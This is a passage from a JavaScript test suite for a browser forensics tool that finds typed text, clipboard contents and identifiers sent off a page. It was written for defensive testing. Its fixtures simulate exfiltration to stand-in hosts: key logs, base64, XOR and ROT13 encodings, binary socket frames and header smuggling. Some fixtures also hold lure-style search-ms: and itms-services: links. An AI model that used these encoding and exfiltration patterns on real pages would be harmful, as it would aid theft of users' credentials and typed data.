  const t0 = Date.parse('2026-11-27T10:00:00Z'); const iso = (ms) => new Date(t0 + ms).toISOString(); const mail = 'Fwr.Test.q7k2@example.invalid';
  const keys = []; for (const ch of mail) { if (/[A-Z@]/.test(ch)) keys.push('Shift'); keys.push(ch); if (keys.length === 6) keys.push('x', 'Backspace'); }
  const b = (s) => Buffer.from(s).toString('base64'); const rec = JSON.stringify({ em: mail, t: 1 }); assert.ok(!b(rec).includes(b(mail).replace(/=+$/, '')), 'the address starts 7 bytes in, so its own base64 is not in b(rec)');
  const bodies = { '/arr': JSON.stringify({ log: keys }), '/joined': keys.join(''), '/b64': JSON.stringify({ d: b(rec) }), '/rev': JSON.stringify({ d: b(rec).split('').reverse().join('') }), '/b64b64': JSON.stringify({ d: b(b(rec)) }), '/back': JSON.stringify({ x: mail.split('').reverse().join('') }), '/part': JSON.stringify({ log: keys.slice(0, 10) }) };
  const list = [{ event_id: 'K0', event_sequence: 0, type: 'session-start', timestamp_utc: iso(0) }, { event_id: 'K1', event_sequence: 1, type: 'input', timestamp_utc: iso(100), tab_id: 'TAB-1', page_url: 'https://login.lure.test/', field: { name: 'email', type: 'email', sensitive: false, value: mail } }];
  Object.keys(bodies).forEach((p, i) => list.push({ event_id: 'R' + i, event_sequence: 2 + i, type: 'network-request', timestamp_utc: iso(200 + i), tab_id: 'TAB-1', page_url: 'https://login.lure.test/', request_id: 'q' + i, method: 'POST', url: 'https://collect' + i + '.other' + i + '.test' + p, post_data: bodies[p] }));
  const m = model.buildCaseModel({ manifest: { case_id: 'KL' }, events: list, artifacts: [] }); const rows = model.deriveDataFlows(m, m.events || list).flows.filter((r) => r.source.kind === 'typed');
  const by = {}; rows.forEach((r) => { by[r.url.replace(/^https:\/\/[^/]+/, '')] = r.encoding; });
  const KL = 'as a key log (key names such as Shift left out, Backspace applied)';
  assert.deepEqual(by, { '/arr': KL, '/joined': KL, '/b64': 'inside base64', '/rev': 'inside reversed base64', '/b64b64': 'inside base64, inside base64', '/back': 'written backwards' }, JSON.stringify(by));
  // The same address as a key log of physical keys (code names, keyCode numbers), compared folded; part of it is not reported
  const CODE = { '.': 'Period', '@': 'Digit2' }; const KC = { '.': 190, '@': 50 }; const codes = []; const kcs = [];
  for (const ch of mail) { if (/[A-Z@]/.test(ch)) { codes.push('ShiftLeft'); kcs.push(16); } codes.push(/[a-z]/i.test(ch) ? 'Key' + ch.toUpperCase() : /\d/.test(ch) ? 'Digit' + ch : CODE[ch]); kcs.push(/[a-z]/i.test(ch) ? ch.toUpperCase().charCodeAt(0) : /\d/.test(ch) ? ch.charCodeAt(0) : KC[ch]); }
  const pb = { '/codes': JSON.stringify({ ev: codes.map((c) => ({ code: c })) }), '/kc': kcs.join(','), '/kcpart': kcs.slice(0, 20).join(',') };
  const list2 = list.slice(0, 2); Object.keys(pb).forEach((p, i) => list2.push({ event_id: 'P' + i, event_sequence: 2 + i, type: 'network-request', timestamp_utc: iso(200 + i), tab_id: 'TAB-1', page_url: 'https://login.lure.test/', request_id: 'p' + i, method: 'POST', url: 'https://k' + i + '.other' + i + '.test' + p, post_data: pb[p] }));
  const m2 = model.buildCaseModel({ manifest: { case_id: 'KL2' }, events: list2, artifacts: [] }); const by2 = {}; model.deriveDataFlows(m2, m2.events || list2).flows.filter((r) => r.source.kind === 'typed').forEach((r) => { by2[r.url.replace(/^https:\/\/[^/]+/, '')] = r.encoding; });
  const PHYS = 'as a key log of physical keys (key codes: compared without letter case, a shifted symbol as its key, US layout)';
  assert.deepEqual(by2, { '/codes': PHYS, '/kc': PHYS }, JSON.stringify(by2));
  // XOR with a repeating key, ROT13, and an address with a quote written escaped in JSON (ordinary fields, matched by the model)
  const xor = (t, key) => { let o = ''; for (let i = 0; i < t.length; i++) o += String.fromCharCode(t.charCodeAt(i) ^ key.charCodeAt(i % key.length)); return o; };
  const rot13 = (t) => t.replace(/[a-z]/gi, (c) => { const bb = c <= 'Z' ? 65 : 97; return String.fromCharCode((c.charCodeAt(0) - bb + 13) % 26 + bb); });
  const xb = { '/xor': JSON.stringify({ d: Buffer.from(xor(rec, 'Sk1m'), 'latin1').toString('base64') }), '/rot': JSON.stringify({ v: rot13(mail) }) };
  const list3 = list.slice(0, 2); Object.keys(xb).forEach((p, i) => list3.push({ event_id: 'X' + i, event_sequence: 2 + i, type: 'network-request', timestamp_utc: iso(200 + i), tab_id: 'TAB-1', page_url: 'https://login.lure.test/', request_id: 'x' + i, method: 'POST', url: 'https://x' + i + '.other' + i + '.test' + p, post_data: xb[p] }));
  const m3 = model.buildCaseModel({ manifest: { case_id: 'KL3' }, events: list3, artifacts: [] }); const by3 = {}; model.deriveDataFlows(m3, m3.events || list3).flows.filter((r) => r.source.kind === 'typed').forEach((r) => { by3[r.url.replace(/^https:\/\/[^/]+/, '')] = r.encoding; });
  assert.deepEqual(by3, { '/xor': 'XOR with a repeating 4-byte key (worked out from the typed value), inside base64', '/rot': 'with its letters shifted 13 places (ROT13)' }, JSON.stringify(by3));
}
console.log('case-model key logs ok');

// Typed text inside a binary socket frame (protobuf-style bytes) is found whatever its byte offset, read from the bytes the
// frame carried (DevTools reports a binary frame as base64, where a value lines up only at offsets divisible by 3), and named binary.
{
  const t0 = Date.parse('2026-11-28T10:00:00Z'); const iso = (ms) => new Date(t0 + ms).toISOString(); const mail = 'Fwr.Test.q7k2@example.invalid'; const v = Buffer.from(mail);
  const list = [{ event_id: 'B0', event_sequence: 0, type: 'session-start', timestamp_utc: iso(0) }, { event_id: 'B1', event_sequence: 1, type: 'input', timestamp_utc: iso(100), tab_id: 'TAB-1', page_url: 'https://login.lure.test/', field: { name: 'email', type: 'email', sensitive: false, value: mail } }];
  for (let k = 0; k < 3; k++) { const buf = Buffer.concat([Buffer.from([0x08, 0x96, 0x01]), Buffer.alloc(k, 0xfa), Buffer.from([0x1a, v.length]), v, Buffer.from([0x20, 0x00, 0xff])]);
    list.push({ event_id: 'W' + k, event_sequence: 2 + k, type: 'websocket-frame-sent', timestamp_utc: iso(200 + k), tab_id: 'TAB-1', page_url: 'https://login.lure.test/', request_id: 'ws' + k, url: 'wss://s' + k + '.other' + k + '.test/r', opcode: 2, payload: buf.toString('base64') }); }
  list.push({ event_id: 'W9', event_sequence: 9, type: 'websocket-frame-sent', timestamp_utc: iso(300), tab_id: 'TAB-1', page_url: 'https://login.lure.test/', request_id: 'ws9', url: 'wss://t.other9.test/r', opcode: 1, payload: 'hello ' + mail });
  const m = model.buildCaseModel({ manifest: { case_id: 'BIN' }, events: list, artifacts: [] }); const rows = model.deriveDataFlows(m, m.events || list).flows.filter((r) => r.source.kind === 'typed');
  const by = {}; rows.forEach((r) => { by[r.host] = r.where + ' | ' + r.encoding; });
  assert.deepEqual(by, { 's0.other0.test': 'in a binary socket frame | as written', 's1.other1.test': 'in a binary socket frame | as written', 's2.other2.test': 'in a binary socket frame | as written', 't.other9.test': 'in a socket frame | as written' }, JSON.stringify(by));
  assert.equal(model.frameText({ opcode: 2, payload: Buffer.from('abc').toString('base64') }), 'abc'); assert.equal(model.frameText({ opcode: 1, payload: 'YWJj' }), 'YWJj', 'a text frame is read as written');
}
console.log('case-model binary frames ok');

// A page that writes what is typed into its own address and sends full addresses as referrers (docs.datadoghq.com, 2026-12-12:
// 129 requests to 43 sites) gave one notable line per site. Three or more other sites that got the text only in the Referer header are
// one line naming each; a site that also got it another way, and the page's own site, keep their own lines.
{
  const t0 = Date.parse('2026-12-12T04:30:00Z'); const iso = (ms) => new Date(t0 + ms).toISOString(); const V = 'fwrprobe7q2 table';
  const list = [{ event_id: 'RF0', event_sequence: 0, type: 'session-start', timestamp_utc: iso(0) }, { event_id: 'RF1', event_sequence: 1, type: 'input', timestamp_utc: iso(100), tab_id: 'TAB-1', page_url: 'https://docs.shop.test/', field: { name: 'q', type: 'search', sensitive: false, value: V, accessible_name: 'Search' } }];
  const ref = 'https://docs.shop.test/?s=' + encodeURIComponent(V);
  const req = (n, url, headers) => list.push({ event_id: 'RQ' + n, event_sequence: list.length, type: 'network-request', timestamp_utc: iso(200 + n * 10), tab_id: 'TAB-1', page_url: 'https://docs.shop.test/', request_id: 'rf' + n, method: 'GET', url, request_headers: headers });
  req(1, 'https://px.ads-a.test/i', { Referer: ref }); req(2, 'https://px.ads-a.test/j', { Referer: ref }); req(3, 'https://sync.ads-b.test/s', { Referer: ref }); req(4, 'https://t.ads-c.test/t', { Referer: ref }); req(5, 'https://m.ads-d.test/m', { Referer: ref });
  req(6, 'https://q.other-e.test/p?q=' + encodeURIComponent(V), { Accept: '*/*' });                                  // in the address: its own line
  req(7, 'https://g.other-f.test/a', { Referer: ref }); req(8, 'https://g.other-f.test/b?k=' + encodeURIComponent(V), {}); // Referer and address: its own lines
  req(9, 'https://api.shop.test/v', { Referer: ref });                                                                   // the page's own site: its own line
  const m = model.buildCaseModel({ manifest: { case_id: 'RF' }, events: list, artifacts: [] }); const es = m.events || list;
  const obs = model.deriveObservations(m, es, model.extractIndicators(m, es)).filter((o) => o.id === 'typed-text-sent-while-typing');
  const titles = obs.map((o) => o.weight + ' ' + o.title);
  const folded = obs.filter((o) => /4 other sites in the Referer header/.test(o.title)); assert.equal(folded.length, 1, JSON.stringify(titles));
  assert.equal(folded[0].weight, 'notable'); ['px.ads-a.test (2 requests)', 'sync.ads-b.test (1 request)', 't.ads-c.test (1 request)', 'm.ads-d.test (1 request)'].forEach((h) => assert.ok(folded[0].detail.includes(h), h + ' in ' + folded[0].detail));
  assert.ok(/address of the document/.test(folded[0].detail), folded[0].detail); assert.ok(folded[0].event_indexes.length >= 6, 'every request and the typing cited');
  ['q.other-e.test', 'g.other-f.test', 'api.shop.test'].forEach((h) => assert.ok(titles.some((x) => x.includes('was sent to ' + h)), h + ' keeps its own line: ' + JSON.stringify(titles)));
  assert.ok(!titles.some((x) => /was sent to (px|sync|t|m)\.ads-/.test(x)), 'folded sites have no line of their own: ' + JSON.stringify(titles));
  // two such sites are not folded
  const two = list.filter((e) => !/ads-[cd]/.test(e.url || '')); const m2 = model.buildCaseModel({ manifest: { case_id: 'RF2' }, events: two, artifacts: [] }); const es2 = m2.events || two;
  const t2 = model.deriveObservations(m2, es2, model.extractIndicators(m2, es2)).filter((o) => o.id === 'typed-text-sent-while-typing').map((o) => o.title);
  assert.ok(t2.some((x) => x.includes('was sent to px.ads-a.test')) && !t2.some((x) => /other sites in the Referer/.test(x)), JSON.stringify(t2));
}
// Typed text in request headers: a page's own header (plain and base64), Referer, and Cookie (from the extra-info headers);
// a header the browser fills in itself is not read.
{
  const t0 = Date.parse('2026-11-28T10:00:00Z'); const iso = (ms) => new Date(t0 + ms).toISOString(); const mail = 'Fwr.Test.q7k2@example.invalid';
  const list = [{ event_id: 'H0', event_sequence: 0, type: 'session-start', timestamp_utc: iso(0) }, { event_id: 'H1', event_sequence: 1, type: 'input', timestamp_utc: iso(100), tab_id: 'TAB-1', page_url: 'https://login.lure.test/', field: { name: 'email', type: 'email', sensitive: false, value: mail } }];
  const req = (n, url, headers) => list.push({ event_id: 'R' + n, event_sequence: list.length, type: 'network-request', timestamp_utc: iso(200 + n), tab_id: 'TAB-1', page_url: 'https://login.lure.test/', request_id: 'h' + n, method: 'GET', url, request_headers: headers });
  req(1, 'https://a.other1.test/p', { 'X-Data': mail, Accept: '*/*' });
  req(2, 'https://b.other2.test/p', { 'x-k': Buffer.from(mail).toString('base64') });
  req(3, 'https://c.other3.test/p', { Referer: 'https://login.lure.test/?e=' + encodeURIComponent(mail) });
  req(4, 'https://d.other4.test/p', { 'User-Agent': 'agent ' + mail });
  req(5, 'https://e.other5.test/p', { Accept: '*/*' });
  list.push({ event_id: 'C5', event_sequence: list.length, type: 'network-request-cookies', timestamp_utc: iso(206), tab_id: 'TAB-1', request_id: 'h5', extra_headers: { Cookie: 'sid=1; em=' + encodeURIComponent(mail) } });
  const m = model.buildCaseModel({ manifest: { case_id: 'HDR' }, events: list, artifacts: [] }); const rows = model.deriveDataFlows(m, m.events || list).flows.filter((r) => r.source.kind === 'typed');
  const by = {}; rows.forEach((r) => { by[r.host] = r.where + ' | ' + r.encoding; });
  assert.deepEqual(by, { 'a.other1.test': 'in the X-Data request header | as written', 'b.other2.test': 'in the x-k request header | base64', 'c.other3.test': 'in the Referer request header | URL-encoded', 'e.other5.test': 'in the Cookie request header | URL-encoded' }, JSON.stringify(by));
  assert.deepEqual(model.headerPayloads({ 'Sec-Fetch-Mode': 'cors', 'X-A': 'abcd', Cookie: 'x=1' }), [['in the X-A request header', 'abcd']], 'browser headers and Cookie are left to their own paths');
  assert.deepEqual(model.headerPayloads({ 'X<b>"evil': 'abcdef' }), [['in the Xbevil request header', 'abcdef']], 'a page-controlled header name is kept to header-name characters');
}
console.log('case-model request headers ok');

// An identifier from the page address sent to another site in a page-set request header is a flow; the same identifier in
// the Referer header (which every third-party request carries) is not counted.
{
  const t0 = Date.parse('2026-11-28T10:00:00Z'); const iso = (ms) => new Date(t0 + ms).toISOString(); const tok = 'rst9Kq2Lm7Xp4Vw8';
  const list = [{ event_id: 'I0', event_sequence: 0, type: 'session-start', timestamp_utc: iso(0) }, { event_id: 'I1', event_sequence: 1, type: 'did-navigate', timestamp_utc: iso(10), tab_id: 'TAB-1', url: 'https://shop.example.test/reset?token=' + tok }];
  list.push({ event_id: 'I2', event_sequence: 2, type: 'network-request', timestamp_utc: iso(20), tab_id: 'TAB-1', page_url: 'https://shop.example.test/reset', request_id: 'i2', method: 'GET', url: 'https://collect.other.test/c', request_headers: { 'X-Session': tok } });
  list.push({ event_id: 'I3', event_sequence: 3, type: 'network-request', timestamp_utc: iso(30), tab_id: 'TAB-1', page_url: 'https://shop.example.test/reset', request_id: 'i3', method: 'GET', url: 'https://cdn.third.test/a.js', request_headers: { Referer: 'https://shop.example.test/reset?token=' + tok } });
  const m = model.buildCaseModel({ manifest: { case_id: 'IDH' }, events: list, artifacts: [] }); const rows = model.deriveDataFlows(m, m.events || list).flows.filter((r) => r.source.kind === 'page-address');
  assert.deepEqual(rows.map((r) => r.host + ' | ' + r.where), ['collect.other.test | in the X-Session request header'], JSON.stringify(rows.map((r) => [r.host, r.where])));
}
console.log('case-model identifier in headers ok');

// Addresses outside the web: an FTP redirect, a File Explorer search, a WhatsApp send link, an Android intent: link (its
// package, scheme and fallback page named) and an iOS install link, each with the decision on handing it to the operating system.
{
  const t0 = Date.parse('2026-11-28T10:00:00Z'); const iso = (ms) => new Date(t0 + ms).toISOString(); let n = 0;
  const e = (type, x) => ({ event_id: 'X' + (++n), event_sequence: n, type, timestamp_utc: iso(n * 10), tab_id: 'TAB-1', page_url: 'https://lure.test/', ...x });
  const perm = (url) => e('permission-request', { permission: 'openExternal', decision: 'denied-by-default', details: { external_url: url } });
  const intent = 'intent://send?text=hi#Intent;scheme=whatsapp;package=com.whatsapp;S.browser_fallback_url=https%3A%2F%2Ffallback.test%2Fget;end';
  const list = [e('session-start', {}), e('did-redirect-navigation', { url: 'ftp://files.test/a.zip' }), perm('ftp://files.test/a.zip'), perm('search-ms:query=invoice&crumb=location:%5C%5Cshare.test%5Cx'), perm('whatsapp://send?phone=10000000000&text=hello'), perm(intent), perm('itms-services://?action=download-manifest&url=https://apps.test/m.plist'), perm('mailto:someone@example.invalid'), e('network-request', { url: 'https://ok.test/', resource_type: 'Document' })];
  const obs = model.deriveObservations(model.buildCaseModel({ manifest: { case_id: 'EXT' }, events: list, artifacts: [] }), list).filter((o) => o.id === 'external-scheme');
  const by = {}; obs.forEach((o) => { by[o.title.split(' (')[0].replace('Page tried to open ', '')] = o; });
  assert.deepEqual(Object.keys(by).sort(), ['ftp:', 'intent:', 'itms-services:', 'mailto:', 'search-ms:', 'whatsapp:'], JSON.stringify(Object.keys(by)));
  assert.equal(by['search-ms:'].weight, 'high'); assert.equal(by['itms-services:'].weight, 'high'); assert.equal(by['ftp:'].weight, 'notable'); assert.equal(by['whatsapp:'].weight, 'notable'); assert.equal(by['mailto:'].weight, 'info');
  assert.match(by['whatsapp:'].title, /^Page tried to open whatsapp: [(]WhatsApp[)] · denied$/); assert.match(by['whatsapp:'].detail, /whatsapp:[/][/]send[?]phone=10000000000&text=hello/);
  assert.match(by['intent:'].detail, /Android app com[.]whatsapp, opened as whatsapp:, fallback page https:[/][/]fallback[.]test[/]get[.]/);
  assert.match(by['ftp:'].detail, /Seen as a redirect, a request to open it outside the browser[.] Opening it outside the browser: denied [(]denied-by-default[)]/);
  assert.ok(!obs.some((o) => /https:|ok[.]test/.test(o.title)), 'web addresses are not listed');
}
console.log('case-model external schemes ok');

// Typed text a script stored: high for a sensitive field, notable for another field stored encoded, informational as written.
{
  const t0 = Date.parse('2026-11-28T10:00:00Z'); const iso = (ms) => new Date(t0 + ms).toISOString(); let n = 0;
  const e = (x) => ({ event_id: 'S' + (++n), event_sequence: n, type: 'typed-text-stored', timestamp_utc: iso(n * 10), tab_id: 'TAB-1', ...x });
  const list = [e({ field_label: 'Password', sensitive: true, value_length: 18, matched_chars: 18, whole_value: true, encoding: 'as a key log (key names such as Shift left out, Backspace applied)', storage_kind: 'storage', store: 'localStorage', key: 'kl' }),
    e({ field_label: 'Email', sensitive: false, value_length: 29, matched_chars: 29, whole_value: true, encoding: 'inside base64', storage_kind: 'cookie', store: 'document.cookie', key: '_c' }),
    e({ field_label: 'Search', sensitive: false, value_length: 17, matched_chars: 17, whole_value: true, encoding: 'as written', storage_kind: 'storage', store: 'localStorage', key: 'recent' })];
  const obs = model.deriveObservations(model.buildCaseModel({ manifest: { case_id: 'ST' }, events: list, artifacts: [] }), list).filter((o) => o.id === 'typed-text-stored');
  const w = {}; obs.forEach((o) => { w[o.title] = o.weight; });
  assert.deepEqual(w, { 'Text typed into “Password” was written to localStorage key “kl” by a script': 'high', 'Text typed into “Email” was written to the cookie “_c” by a script': 'notable', 'Text typed into “Search” was written to localStorage key “recent” by a script': 'info' }, JSON.stringify(w));
  assert.match(obs[0].detail, /The whole text [(]18 characters, a sensitive field[)] was found in what a script wrote to localStorage key “kl”, written as a key log/);
}
console.log('case-model typed text stored ok');

// Capture channels list typed text a script stored, copies the page replaced, and clipboard text a page read and sent.
{
  const t0 = Date.parse('2026-11-29T10:00:00Z'); const iso = (ms) => new Date(t0 + ms).toISOString(); let n = 0;
  const e = (type, x) => ({ event_id: 'Q' + (++n), event_sequence: n, type, timestamp_utc: iso(n * 10), tab_id: 'TAB-1', ...x });
  const list = [e('copy', { is_trusted: true }), e('clipboard-write-attempt', { operation: 'write', method: 'copy-event clipboardData.setData' }),
    e('clipboard-selection-compared', { copy_event_id: 'Q1', write_event_id: 'Q2', relation: 'different text', selection_length: 42, selection_kind: 'Ethereum-style address', written_length: 42, written_kind: 'Ethereum-style address', write_method: 'copy-event clipboardData.setData' }),
    e('clipboard-selection-compared', { copy_event_id: 'Q1', write_event_id: 'Q2', relation: 'the same text', selection_length: 5, written_length: 5 }),
    e('typed-text-stored', { field_label: 'Password', sensitive: true, value_length: 18, matched_chars: 11, whole_value: false, encoding: 'as written', storage_kind: 'storage', store: 'localStorage', key: 'kl' }),
    e('typed-text-stored', { field_label: 'Password', sensitive: true, value_length: 18, matched_chars: 18, whole_value: true, encoding: 'as a key log (key names such as Shift left out, Backspace applied)', storage_kind: 'storage', store: 'localStorage', key: 'kl' }),
    e('clipboard-text-sent', { value_length: 40, value_sha256: 'ab', matched_chars: 40, whole_value: true, encoding: 'base64', where: 'in the body', host: 'collect.test', other_site: true })];
  const cc = model.deriveCaptureChannels(model.buildCaseModel({ manifest: { case_id: 'CC' }, events: list, artifacts: [] }), list);
  assert.equal(cc.typed_stored.length, 1); assert.equal(cc.typed_stored[0].whole, true); assert.equal(cc.typed_stored[0].max_chars, 18); assert.deepEqual(Object.keys(cc.typed_stored[0].encodings).length, 2); assert.equal(cc.typed_stored[0].place, 'localStorage key “kl”');
  assert.equal(cc.copies_replaced.length, 1, 'the same text is not listed'); assert.deepEqual(cc.copies_replaced[0].event_indexes, [2, 0, 1]);
  assert.equal(cc.clipboard_sent.length, 1); assert.equal(cc.clipboard_sent[0].host, 'collect.test'); assert.equal(cc.clipboard_sent[0].other_site, true);
}
console.log('case-model capture channels for stored text and copies ok');

// An embedded frame's in-page navigation (did-navigate-in-page with is_main_frame false; an ad frame on a real site did this) does not
// change the tab's address, so the page's own cookies are not called third-party by the frame's site.
{ const t0 = Date.parse('2026-12-05T07:13:10Z'); const at = (ms) => new Date(t0 + ms).toISOString();
  const ev = [{ event_id: 'N0', type: 'session-start', timestamp_utc: at(0) }, { event_id: 'N1', type: 'tab-created', timestamp_utc: at(10), tab_id: 'TAB-n', url: 'https://www.site-example.test/' },
    { event_id: 'N2', type: 'did-navigate', timestamp_utc: at(100), tab_id: 'TAB-n', url: 'https://www.site-example.test/', http_response_code: 200 },
    { event_id: 'N3', type: 'did-navigate-in-page', timestamp_utc: at(900), tab_id: 'TAB-n', url: 'https://buyers.ad-example.test/conversion?x=1', is_main_frame: false },
    { event_id: 'N4', type: 'cookie-jar-snapshot', timestamp_utc: at(1000), cookie_count: 1, cookies: [{ name: 'fs_uid', domain: '.site-example.test', path: '/', secure: true, http_only: false, same_site: 'lax', session: false, expires_utc: '2027-12-05T00:00:00.000Z', value_length: 20, value_sha256: 'ab' }] },
    { event_id: 'N5', type: 'did-navigate-in-page', timestamp_utc: at(1100), tab_id: 'TAB-n', url: 'https://www.site-example.test/#pricing', is_main_frame: true },
    { event_id: 'N6', type: 'session-end', timestamp_utc: at(1200) }];
  const m = model.buildCaseModel({ manifest: { case_id: 'CASE-N' }, events: ev, artifacts: [] });
  assert.equal(m.tabs['TAB-n'].url, 'https://www.site-example.test/#pricing', 'the tab keeps its own address; a main-frame in-page change still counts');
  assert.ok(!m.tabs['TAB-n'].urls.includes('https://buyers.ad-example.test/conversion?x=1'), 'the frame address is not one of the tab’s addresses');
  const ck = model.extractIndicators(m, ev).cookies.find((c) => c.name === 'fs_uid'); assert.equal(ck.third_party, false, 'the page’s own cookie is first-party');
}
console.log('case-model frame in-page navigation ok');
// A script that sets a cookie for a public suffix (.com; ad pixels probe the widest domain that sticks this way) or for a domain that
// does not cover the page ("null" as written by one script) makes a cookie no browser stores: it is listed as refused, not as a
// third-party cookie, and the jar at the end does not hold it.
{ const t0 = Date.parse('2026-12-05T09:17:00Z'); const at = (ms) => new Date(t0 + ms).toISOString(); const page = 'https://www.shop-example.com/';
  const w = (id, ms, name, domain) => ({ event_id: id, type: 'main-world-hook-event', timestamp_utc: at(ms), tab_id: 'TAB-p', page_url: page, hook_event_name: 'cookie-write', hook_data: { name, value_length: 30, value_hash: 'aa', classification: 'plain', secure: false, samesite: 'Lax', domain, path: '/', expires: 'Fri, 05 Mar 2027 09:17:17 GMT', deleting: false } });
  const ev = [{ event_id: 'P0', type: 'session-start', timestamp_utc: at(0) }, { event_id: 'P1', type: 'tab-created', timestamp_utc: at(10), tab_id: 'TAB-p', url: page },
    { event_id: 'P2', type: 'did-navigate', timestamp_utc: at(100), tab_id: 'TAB-p', url: page, http_response_code: 200 },
    w('P3', 200, '_fbp', '.com'), w('P4', 210, '_fbp', '.shop-example.com'), w('P5', 220, '_probe', 'null'), w('P5b', 230, '_ga', 'shop-example.com'), Object.assign(w('P5c', 240, 'PREF', 'www.video-example.com'), { origin: 'https://www.video-example.com', frame: 'subframe' }),
    { event_id: 'P6', type: 'cookie-jar-snapshot', timestamp_utc: at(900), cookie_count: 1, cookies: [{ name: '_fbp', domain: '.shop-example.com', path: '/', secure: false, http_only: false, same_site: 'lax', session: false, expires_utc: '2027-03-05T09:17:17.000Z', value_length: 30, value_sha256: 'aa' }] },
    { event_id: 'P7', type: 'session-end', timestamp_utc: at(1000) }];
  const m = model.buildCaseModel({ manifest: { case_id: 'CASE-P' }, events: ev, artifacts: [] }); const ind = model.extractIndicators(m, ev);
  const tld = ind.cookies.find((c) => c.name === '_fbp' && c.domain === 'com'); const own = ind.cookies.find((c) => c.name === '_fbp' && c.domain === 'shop-example.com'); const nul = ind.cookies.find((c) => c.name === '_probe');
  assert.equal(tld.refused, true); assert.equal(tld.third_party, false, 'a refused write is not a third-party cookie'); assert.ok(tld.issues.some((x) => /not stored/.test(x) && /public suffix/.test(x) && /not in the jar/.test(x)), JSON.stringify(tld.issues));
  assert.equal(nul.refused, true); assert.ok(nul.issues.some((x) => /does not cover the document that wrote it/.test(x)), JSON.stringify(nul.issues));
  assert.equal(own.refused, false); assert.equal(own.third_party, false); assert.equal(own.in_jar_at_end, true);
  const ga = ind.cookies.find((c) => c.name === '_ga'); assert.equal(ga.domain, 'shop-example.com', 'a domain written without a leading dot keeps every letter'); assert.equal(ga.refused, false, 'the page’s own domain without a dot is accepted: ' + JSON.stringify(ga.issues));
  const pref = ind.cookies.find((c) => c.name === 'PREF'); assert.equal(pref.refused, false, 'an embedded frame sets a cookie for its own domain: judged by the frame’s origin, not the top page: ' + JSON.stringify(pref.issues));
  assert.equal(ind.summary.third_party_cookies, 1, 'the frame’s own cookie is third-party to the page; the two refused writes are not counted');
}
console.log('case-model refused cookie writes ok');
// A ticked check box or chosen option whose name looks
// sensitive is not a credential input; and the list of credential-like inputs holds no hash, also for cases recorded with one
{
  const t1 = Date.parse('2026-12-07T09:00:00Z'); const iso = (ms) => new Date(t1 + ms).toISOString();
  const box = (id, ms, type, extra) => ({ event_id: id, event_sequence: ms, type: 'input', timestamp_utc: iso(ms), tab_id: 'TAB-1', page_url: 'https://shop.example/consent', field: Object.assign({ name: '', id: 'CybotCookiebotDialogBodyLevelButtonMarketing', type, value_length: 2, value_hash: 'b8d31e852725afb1', sensitive: true }, extra || {}) });
  const post = { event_id: 'P1', event_sequence: 900, type: 'network-request', timestamp_utc: iso(900), tab_id: 'TAB-1', page_url: 'https://shop.example/consent', request_id: 'p1', method: 'POST', url: 'https://shop.example/save', has_post_data: true, post_data: 'a=1' };
  const run = (list) => { const evs = [{ event_id: 'S', event_sequence: 0, type: 'session-start', timestamp_utc: iso(0) }].concat(list, [post]); const mm = model.buildCaseModel({ manifest: { case_id: 'CB' }, events: evs, artifacts: [] }); const ind = model.extractIndicators(mm, mm.events || evs); return { ind, obs: model.deriveObservations(mm, mm.events || evs, ind) }; };
  const ticked = run([box('B1', 100, 'checkbox', { checked: true }), box('B2', 200, 'select-one')]);
  assert.equal(ticked.ind.credential_inputs.length, 0, 'a ticked box and a chosen option are not credential inputs'); assert.ok(!ticked.obs.some((o) => o.id === 'credential-input'), 'and give no credential-input observation');
  const typed = run([box('T1', 100, 'password', { id: 'pw', name: 'password', value_length: 9 })]);
  assert.equal(typed.ind.credential_inputs.length, 1); assert.equal(typed.ind.credential_inputs[0].hash, undefined, 'no hash is carried into the list'); assert.ok(typed.obs.some((o) => o.id === 'credential-input'));
}
console.log('case-model credential inputs: text entry only, no hash ok');
// Keys that gave no input event are text typed all the same (joined, Backspace applied); keys a field reported, keys the
// recorder withheld, and a few shortcut keys are not
{
  const t1 = Date.parse('2026-12-07T10:00:00Z'); const iso = (ms) => new Date(t1 + ms).toISOString(); let n = 0;
  const key = (ms, k, extra) => Object.assign({ event_id: 'KD' + (++n), event_sequence: n, type: 'keydown', timestamp_utc: iso(ms), tab_id: 'TAB-1', page_url: 'https://shop.example/', is_trusted: true, key: k, code: 'x', modifiers: {}, target: { tag: 'BODY', selector: 'body' } }, extra || {});
  const req = (ms, body, host) => ({ event_id: 'RQ' + (++n), event_sequence: n, type: 'network-request', timestamp_utc: iso(ms), tab_id: 'TAB-1', page_url: 'https://shop.example/', request_id: 'r' + n, method: 'POST', url: 'https://' + (host || 'collect.other.test') + '/c', has_post_data: true, post_data: body });
  const typed = (list) => { const evs = [{ event_id: 'S', event_sequence: 0, type: 'session-start', timestamp_utc: iso(0) }].concat(list); const mm = model.buildCaseModel({ manifest: { case_id: 'NK' }, events: evs, artifacts: [] }); return model.deriveDataFlows(mm, mm.events || evs).flows.filter((r) => r.source.kind === 'typed').map((r) => [r.source.label, r.source.value]); };
  const press = (text, t, extra) => text.split('').map((ch, i) => key(t + i * 120, ch, extra));
  // typed on the page with no field, one wrong key removed with Backspace
  const a = press('secretx', 100).concat([key(1000, 'Backspace')], press(' words 42', 1200), [req(4000, JSON.stringify({ t: 'secret words 42' }))]);
  assert.deepEqual(typed(a).filter((x) => x[1] === 'secret words 42'), [['the page, outside any field (keys with no input event)', 'secret words 42']]);
  // the same keys, each followed by an input event of a field: the field's value is the source, the keys are not
  const b = []; 'secret words 42'.split('').forEach((ch, i) => { b.push(key(100 + i * 120, ch, { target: { tag: 'INPUT', accessible_name: 'Note' } })); b.push({ event_id: 'IN' + (++n), event_sequence: n, type: 'input', timestamp_utc: iso(110 + i * 120), tab_id: 'TAB-1', page_url: 'https://shop.example/', target: { selector: 'input#n', accessible_name: 'Note' }, field: { id: 'n', type: 'text', sensitive: false, value: 'secret words 42'.slice(0, i + 1) } }); }); b.push(req(4000, JSON.stringify({ t: 'secret words 42' })));
  assert.deepEqual(typed(b).filter((x) => x[1] === 'secret words 42').map((x) => x[0]), ['Note'], 'keys a field reported are not counted twice');
  // keys the recorder withheld, a code box, a keypad key, untrusted keys and three shortcut keys give nothing
  assert.deepEqual(typed(press('withheld-keys-1', 100).map((e) => Object.assign(e, { key: '[REDACTED]' })).concat([req(4000, 'x=withheld-keys-1')])), []);
  assert.deepEqual(typed(press('dispatched-by-page', 100, { is_trusted: false }).concat([req(4000, 'x=dispatched-by-page')])), []);
  assert.deepEqual(typed(press('jkj', 100).concat([req(4000, 'x=jkj')])), []);
  // Enter ends a run: two runs are two values
  const c = press('first words 1', 100).concat([key(2500, 'Enter')], press('second words 2', 3000), [req(6000, 'a=first words 1&b=second words 2')]);
